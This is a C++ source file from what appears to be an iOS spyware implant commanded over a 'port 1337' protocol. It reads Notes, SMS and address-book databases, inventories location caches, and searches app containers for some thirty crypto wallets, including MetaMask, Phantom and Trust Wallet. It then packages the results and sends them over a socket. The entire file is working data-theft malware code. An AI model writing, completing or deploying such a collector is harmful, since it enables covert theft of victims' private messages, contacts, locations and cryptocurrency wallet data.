// DataCollector.cpp - memo / sms / contacts / location / wallet 采集实现
// 对接 1337 端口协议命令（PROTOCOL.md §1.3）
#include "acquisition/DataCollector.h"
#include <sqlite3.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <ctime>
#include <sstream>
#include <fstream>

namespace acquisition {

// ============================================================================
// 工具函数
// ============================================================================

const char* DataCollector::DefaultMemoDB() {
    return "/var/mobile/Library/Notes/notes.sqlite";
}
const char* DataCollector::DefaultSmsDB() {
    return "/var/mobile/Library/SMS/sms.db";
}
const char* DataCollector::DefaultAddressBookDB() {
    return "/var/mobile/Library/AddressBook/AddressBook.sqlitedb";
}
const char* DataCollector::DefaultLocationDir() {
    return "/var/mobile/Library/Caches/locationd";
}
const char* DataCollector::DefaultContainerRoot() {
    return "/var/mobile/Containers/Data/Application";
}

std::string DataCollector::XmlEscape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 16);
    for (unsigned char c : s) {
        switch (c) {
            case '&': out += "&amp;"; break;
            case '<': out += "&lt;"; break;
            case '>': out += "&gt;"; break;
            case '"': out += "&quot;"; break;
            case '\'': out += "&apos;"; break;
            default:
                if (c < 0x20 && c != '\n' && c != '\r' && c != '\t') out += ' ';
                else out += (char)c;
        }
    }
    return out;
}

std::string DataCollector::JsonEscape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 16);
    for (unsigned char c : s) {
        switch (c) {
            case '\\': out += "\\\\"; break;
            case '"': out += "\\\""; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    char buf[8];
                    snprintf(buf, sizeof(buf), "\\u%04x", c);
                    out += buf;
                } else out += (char)c;
        }
    }
    return out;
}

static long long FileSizeOf(const char* path) {
    struct stat st;
    if (stat(path, &st) != 0) return -1;
    return (long long)st.st_size;
}

static std::string TimeToStr(sqlite3_int64 ts) {
    if (ts <= 0) return "0";
    // Apple 参考时间 2001-01-01 与 Unix 时间 978307200 的差
    // notes/sms 的时间戳可能已经是 unix epoch，也可能是 apple epoch，这里直接原样输出
    char buf[64];
    snprintf(buf, sizeof(buf), "%lld", ts);
    return buf;
}

static std::string ColumnText(sqlite3_stmt* st, int col) {
    const unsigned char* p = sqlite3_column_text(st, col);
    if (!p) return "";
    return std::string((const char*)p);
}

// 第 87 轮：SqliteToXml(115-120) 与 CollectContacts(236-240) 两处逐字同形的 3 行 prepare 失败分支
// （res.error = std::string("prepare failed: ") + sqlite3_errmsg(db);
//   sqlite3_close(db);
//   return res;）
// → 收口为文件内 static 函数 APPrepareFailed（引用入参保留 res 已设字段，按值返回）。
static CollectionResult APPrepareFailed(CollectionResult& res, sqlite3* db) {
    res.error = std::string("prepare failed: ") + sqlite3_errmsg(db);
    sqlite3_close(db);
    return res;
}

// 通用 SQL 采集：将结果拼成 XML 行
static CollectionResult SqliteToXml(const char* dbPath,
                                    const char* sql,
                                    const std::string& rootTag,
                                    const std::string& rowTag,
                                    const std::vector<std::string>& colNames) {
    CollectionResult res;
    res.format = "xml";
    if (!dbPath || FileSizeOf(dbPath) < 0) {
        res.error = std::string("db not found: ") + (dbPath ? dbPath : "(null)");
        return res;
    }
    sqlite3* db = nullptr;
    if (sqlite3_open_v2(dbPath, &db, SQLITE_OPEN_READONLY, nullptr) != SQLITE_OK) {
        res.error = std::string("sqlite open failed: ") + (db ? sqlite3_errmsg(db) : "?");
        if (db) sqlite3_close(db);
        return res;
    }
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db, sql, -1, &st, nullptr) != SQLITE_OK) {
        return APPrepareFailed(res, db);
    }

    std::ostringstream xml;
    xml << "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<" << rootTag << ">\n";
    int cols = sqlite3_column_count(st);
    while (sqlite3_step(st) == SQLITE_ROW) {
        xml << "  <" << rowTag << ">";
        for (int i = 0; i < cols; i++) {
            std::string name = (i < (int)colNames.size()) ? colNames[i]
                                : (sqlite3_column_name(st, i) ? sqlite3_column_name(st, i) : "col");
            std::string val = ColumnText(st, i);
            xml << "<" << name << ">" << DataCollector::XmlEscape(val) << "</" << name << ">";
        }
        xml << "</" << rowTag << ">\n";
        res.records++;
    }
    xml << "</" << rootTag << ">\n";
    sqlite3_finalize(st);
    sqlite3_close(db);
    res.content = xml.str();
    res.ok = true;
    return res;
}

// 先跑主查询, 未成功再跑版本兼容的回退查询并返回其结果（CollectMemo / CollectSMS 共用）
static CollectionResult SqliteToXmlWithFallback(const char* dbPath,
                                                const char* primarySql,
                                                const std::vector<std::string>& primaryCols,
                                                const char* fallbackSql,
                                                const std::vector<std::string>& fallbackCols,
                                                const std::string& rootTag,
                                                const std::string& rowTag) {
    CollectionResult r = SqliteToXml(dbPath, primarySql, rootTag, rowTag, primaryCols);
    if (r.ok) return r;
    return SqliteToXml(dbPath, fallbackSql, rootTag, rowTag, fallbackCols);
}

// ============================================================================
// memo - 备忘录
// ============================================================================

CollectionResult DataCollector::CollectMemo(const char* dbPath) {
    const char* path = dbPath ? dbPath : DefaultMemoDB();
    // notes.sqlite: ZNOTE(ZTITLE/ZSNIPPET/ZACCOUNT), ZATTACHMENT, ZACCOUNT
    // 不同 iOS 版本表名略有差异，优先 ZNOTE，失败回退 ZNOTEBODY
    return SqliteToXmlWithFallback(
        path,
        "SELECT Z_PK, ZTITLE, ZSNIPPET, ZMODIFICATIONDATE "
        "FROM ZNOTE ORDER BY ZMODIFICATIONDATE DESC LIMIT 2000",
        {"id", "title", "snippet", "modified"},
        "SELECT Z_PK, ZTITLE, ZSNIPPET FROM ZNOTEBODY ORDER BY Z_PK DESC LIMIT 2000",
        {"id", "title", "snippet"},
        "notes", "note");
}

// ============================================================================
// sms - 短信
// ============================================================================

CollectionResult DataCollector::CollectSMS(const char* dbPath) {
    const char* path = dbPath ? dbPath : DefaultSmsDB();
    // sms.db: message(ROWID, address, text, date, is_from_me, handle_id)
    // iOS 14+: message 表 address 字段仍在；iOS 16+ 用 handle + message 关联
    return SqliteToXmlWithFallback(
        path,
        "SELECT m.ROWID, m.address, m.text, m.date, m.is_from_me, m.service "
        "FROM message m ORDER BY m.date DESC LIMIT 5000",
        {"id", "address", "text", "date", "is_from_me", "service"},
        // iOS 16+ 结构: handle(id, address) JOIN message(ROWID, handle_id, text, date, is_from_me)
        "SELECT m.ROWID, h.address, m.text, m.date, m.is_from_me "
        "FROM message m LEFT JOIN handle h ON m.handle_id = h.ROWID "
        "ORDER BY m.date DESC LIMIT 5000",
        {"id", "address", "text", "date", "is_from_me"},
        "messages", "message");
}

// ============================================================================
// contacts - 通讯录（VCF）
// ============================================================================

static std::string VcfEscape(const std::string& s) {
    std::string out;
    for (char c : s) {
        if (c == '\n' || c == '\r') continue;
        if (c == '\\' || c == ',' || c == ';') out += '\\';
        out += c;
    }
    return out;
}

CollectionResult DataCollector::CollectContacts(const char* dbPath) {
    CollectionResult res;
    res.format = "vcf";
    const char* path = dbPath ? dbPath : DefaultAddressBookDB();
    if (!path || FileSizeOf(path) < 0) {
        res.error = std::string("db not found: ") + (path ? path : "(null)");
        return res;
    }
    sqlite3* db = nullptr;
    if (sqlite3_open_v2(path, &db, SQLITE_OPEN_READONLY, nullptr) != SQLITE_OK) {
        res.error = "sqlite open failed";
        if (db) sqlite3_close(db);
        return res;
    }

    const char* sql =
        "SELECT " "p.ROWID, p.First, p.Last, "
        "v.value AS phone, e.value AS email "
        "FROM ABPerson p "
        "LEFT JOIN ABMultiValue v ON v.record_id = p.ROWID AND v.property = 3 "
        "LEFT JOIN ABMultiValue e ON e.record_id = p.ROWID AND e.property = 4 "
        "ORDER BY p.ROWID";
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(db, sql, -1, &st, nullptr) != SQLITE_OK) {
        // 回退: 最简结构
        const char* sql2 = "SELECT ROWID, First, Last FROM ABPerson ORDER BY ROWID";
        if (sqlite3_prepare_v2(db, sql2, -1, &st, nullptr) != SQLITE_OK) {
            return APPrepareFailed(res, db);
        }
    }

    std::ostringstream vcf;
    vcf << "BEGIN:VCARD\nVERSION:3.0\n";
    while (sqlite3_step(st) == SQLITE_ROW) {
        long long rid = sqlite3_column_int64(st, 0);
        std::string first = ColumnText(st, 1);
        std::string last  = ColumnText(st, 2);
        std::string full = (last + " " + first).substr(last.empty() ? 1 : 0);
        std::string node = "BEGIN:VCARD\nVERSION:3.0\n";
        char buf[128];
        snprintf(buf, sizeof(buf), "X-ROWID:%lld\n", rid);
        node += buf;
        node += "FN:" + VcfEscape(full) + "\n";
        if (!last.empty()) node += "N:" + VcfEscape(last) + ";" + VcfEscape(first) + ";;;\n";
        if (sqlite3_column_count(st) > 3) {
            std::string phone = ColumnText(st, 3);
            if (!phone.empty()) node += "TEL;TYPE=CELL:" + VcfEscape(phone) + "\n";
        }
        if (sqlite3_column_count(st) > 4) {
            std::string email = ColumnText(st, 4);
            if (!email.empty()) node += "EMAIL:" + VcfEscape(email) + "\n";
        }
        node += "END:VCARD\n";
        vcf << node;
        res.records++;
    }
    vcf << "END:VCARD\n"; // 兼容结束标记
    sqlite3_finalize(st);
    sqlite3_close(db);
    res.content = vcf.str();
    res.ok = true;
    return res;
}

// ============================================================================
// location - 位置历史（JSON）
// ============================================================================

CollectionResult DataCollector::CollectLocation(const char* cacheDir) {
    CollectionResult res;
    res.format = "json";
    const char* dir = cacheDir ? cacheDir : DefaultLocationDir();
    DIR* d = opendir(dir);
    if (!d) {
        res.error = std::string("dir not found: ") + (dir ? dir : "(null)");
        return res;
    }

    std::ostringstream js;
    js << "{\"source\":\"" << JsonEscape(dir) << "\",\"files\":[";
    bool first = true;
    struct dirent* e;
    int count = 0;
    while ((e = readdir(d)) != nullptr) {
        if (e->d_name[0] == '.') continue;
        std::string full = std::string(dir) + "/" + e->d_name;
        struct stat st;
        if (stat(full.c_str(), &st) != 0) continue;
        if (S_ISDIR(st.st_mode)) continue;
        if (!first) js << ",";
        first = false;
        js << "{\"name\":\"" << JsonEscape(e->d_name)
           << "\",\"size\":" << (long long)st.st_size
           << ",\"mtime\":" << (long long)st.st_mtime << "}";
        count++;
    }
    closedir(d);

    js << "],\"plist\":";
    // clients.plist 含各 App 的位置授权信息（bplist 支持较弱，按存在性输出）
    std::string clients = std::string(dir) + "/clients.plist";
    long long sz = FileSizeOf(clients.c_str());
    if (sz >= 0) {
        js << "{\"path\":\"" << JsonEscape(clients) << "\",\"size\":" << sz << "}";
    } else {
        js << "null";
    }
    js << ",\"records\":" << count << "}";

    res.content = js.str();
    res.records = count;
    res.ok = true;
    return res;
}

// ============================================================================
// wallet - 加密货币钱包（JSON）
// ============================================================================

static const char* kWallets[][3] = {
    {"com.phantom.app",            "Phantom",        "Documents"},
    {"app.phantom",                "Phantom",        "Documents"},
    {"com.phantom.solana",         "Phantom Solana", "Documents"},
    {"org.toshi",                  "Coinbase Wallet","Documents"},
    {"com.coinbase.wallet",        "Coinbase Wallet","Library"},
    {"com.bitkeep.wallet",         "BitKeep",        "Documents"},
    {"com.coin98.wallet",          "Coin98",         "Documents"},
    {"com.exodus.wallet",          "Exodus",         "Documents"},
    {"com.onekey.wallet",          "OneKey",         "Documents"},
    {"io.metamask",                "MetaMask",       "Documents"},
    {"io.metamask.MetaMask",       "MetaMask",       "Documents"},
    {"com.trustwallet.app",        "Trust Wallet",   "Documents"},
    {"com.walletconnect.wallet",   "WalletConnect",  "Documents"},
    {"com.binance.wallet",         "Binance Wallet", "Documents"},
    {"com.okex.wallet",            "OKX Wallet",     "Documents"},
    {"com.okex.okexwallet",        "OKX Wallet",     "Documents"},
    {"com.okx.wallet",             "OKX Wallet",     "Documents"},
    {"com.okx.app",                "OKX",            "Documents"},
    {"com.okx.okx",                "OKX",            "Documents"},
    {"com.okcoin.app",             "OKCoin",         "Documents"},
    {"com.huobi.wallet",           "Huobi Wallet",   "Documents"},
    {"im.token.app",               "imToken",        "Documents"},
    {"vip.mytokenpocket",          "TokenPocket",    "Documents"},
    {"pro.tokenpocket.tp",         "TokenPocket",    "Documents"},
    {"com.tokenpocket.ios",        "TokenPocket",    "Documents"},
    {"com.global.wallet.ios",      "Global Wallet",  "Documents"},
    {"com.tronlink.hdwallet",      "TronLink",       "Documents"},
    {"com.tronlink.wallet",        "TronLink",       "Documents"},
    {"com.mathwallet",             "MathWallet",     "Documents"},
    {"com.safepal.wallet",         "SafePal",        "Documents"},
    {"2BFB48Q7AB.com.bitpie.wallet","Bitpie",        "Documents"},
};
static const int kWalletsCount = sizeof(kWallets) / sizeof(kWallets[0]);

CollectionResult DataCollector::CollectWallet(const char* containerRoot) {
    CollectionResult res;
    res.format = "json";
    const char* root = containerRoot ? containerRoot : DefaultContainerRoot();
    DIR* rd = opendir(root);
    if (!rd) {
        res.error = std::string("container root not found: ") + root;
        return res;
    }

    // 扫描每个容器目录的 metadata.plist 获取 MCMMetadataIdentifier
    std::ostringstream js;
    js << "{\"root\":\"" << JsonEscape(root) << "\",\"wallets\":[";
    bool first = true;
    int count = 0;
    struct dirent* e;
    while ((e = readdir(rd)) != nullptr) {
        if (e->d_name[0] == '.') continue;
        if (strlen(e->d_name) != 36) continue; // UUID 目录

        std::string cpath = std::string(root) + "/" + e->d_name;
        std::string meta = cpath +
            "/.com.apple.mobile_container_manager.metadata.plist";
        std::ifstream mf(meta, std::ios::binary);
        if (!mf) continue;
        std::string buf((std::istreambuf_iterator<char>(mf)),
                        std::istreambuf_iterator<char>());
        size_t pos = buf.find("MCMMetadataIdentifier");
        if (pos == std::string::npos) continue;
        size_t gt = buf.find('>', pos);
        size_t lt = buf.find('<', gt == std::string::npos ? pos : gt + 1);
        if (gt == std::string::npos || lt == std::string::npos) continue;
        std::string ident = buf.substr(gt + 1, lt - gt - 1);
        // 去掉两端空白
        while (!ident.empty() && (ident.back() == '\n' || ident.back() == ' ')) ident.pop_back();

        for (int i = 0; i < kWalletsCount; i++) {
            if (ident == kWallets[i][0]) {
                std::string sub = cpath + "/" + kWallets[i][2];
                long long sz = FileSizeOf(sub.c_str());
                if (!first) js << ",";
                first = false;
                js << "{\"bundle\":\"" << JsonEscape(ident) << "\",\"name\":\""
                   << JsonEscape(kWallets[i][1]) << "\",\"path\":\""
                   << JsonEscape(sub) << "\",\"size\":" << (sz > 0 ? sz : 0) << "}";
                count++;
                break;
            }
        }
    }
    closedir(rd);

    js << "],\"records\":" << count << "}";
    res.content = js.str();
    res.records = count;
    res.ok = true;
    return res;
}

// ============================================================================
// 发送
// ============================================================================

bool DataCollector::SendOverFd(int fd, const CollectionResult& result) {
    if (fd < 0) return false;
    if (!result.ok) {
        std::string err = "{\"status\":\"error\",\"error\":\"" +
                          JsonEscape(result.error) + "\"}";
        ssize_t n = send(fd, err.c_str(), err.size(), 0);
        return n == (ssize_t)err.size();
    }
    size_t sent = 0;
    const char* p = result.content.c_str();
    size_t total = result.content.size();
    while (sent < total) {
        ssize_t n = send(fd, p + sent, total - sent, 0);
        if (n <= 0) return false;
        sent += (size_t)n;
    }
    return true;
}

} // namespace acquisition
